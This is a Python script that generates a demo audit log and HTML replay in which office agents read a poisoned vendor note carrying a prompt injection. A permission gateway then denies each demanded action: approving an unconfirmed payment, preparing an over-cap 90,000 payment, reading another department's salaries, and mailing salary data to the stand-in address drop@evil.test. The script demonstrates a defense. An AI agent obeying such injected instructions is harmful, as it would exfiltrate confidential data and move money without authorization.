"""Produce a short, self-contained audit log that shows ONE injection being stopped, plus its viewer.

    python -m office.injection_demo      # -> out/injection-demo.jsonl and out/injection-demo.html

The story the clip tells: agents do normal work, an agent reads a poisoned external document
(the injection enters), and then every forbidden action the injected note demands -- approve an
unconfirmed payment, prepare a 90,000 payment over the cap, read another department's salaries,
mail data to an outside address -- is denied at the one gateway. The log drives the pixel replay;
nothing is faked in the UI. Record ~30 seconds of out/injection-demo.html for the README.
"""
import sys
from . import animation
from .demo import build
from .gateway import serve
from .agents import Client
from .spicedb import SpiceDB, ROOT


def generate():
    db = SpiceDB()
    try:
        # build() logs the hire/delegate events into this same log, so the viewer's departments
        # and desks are built entirely from the log -- nothing in the UI is invented.
        w = build(db, "out/injection-demo.jsonl")   # alice/bob/carol, agents, invoice-42, poisoned vendor-note, hr salaries
        server = serve(w.gw)
        base = f"http://127.0.0.1:{server.server_port}"
        bot = {n: Client(base, n, k) for n, k in w.keys.items()}

        bot["bob-bot"].act("bob", "payment:prepare", "inv-42", {"dept": "finance", "amount": 1200})  # allow: real work
        bot["alice-bot"].act("alice", "doc:read", "invoice-42")                                      # allow: real work
        bot["alice-bot"].act("alice", "doc:read", "vendor-note")                                     # allow: INJECTION enters (poison, taints)
        bot["alice-bot"].act("alice", "payment:approve", "inv-42")                                   # DENY: tainted, no human confirmed
        bot["bob-bot"].act("bob", "payment:prepare", "evil-1", {"dept": "finance", "amount": 90000}) # DENY: over the money cap
        bot["alice-bot"].act("alice", "doc:read", "salaries")                                        # DENY: another department's data
        bot["carol-bot"].act("carol", "doc:read", "handbook")                                        # allow: injection enters carol too
        bot["carol-bot"].act("carol", "mail:send", "drop@evil.test", {"body": "salary data"})        # DENY: not an allowed recipient

        server.shutdown()
        raw = animation.read_lines(w.gw.audit.path)
        html = ROOT / "out/injection-demo.html"
        html.write_text(animation.build(raw))
        print(f"{w.gw.audit.path}: {len(raw)} rows")
        print(f"{html}: open and record ~30s (scrub the red denials) for the README clip")
        return 0
    finally:
        db.stop()


if __name__ == "__main__":
    sys.exit(generate())
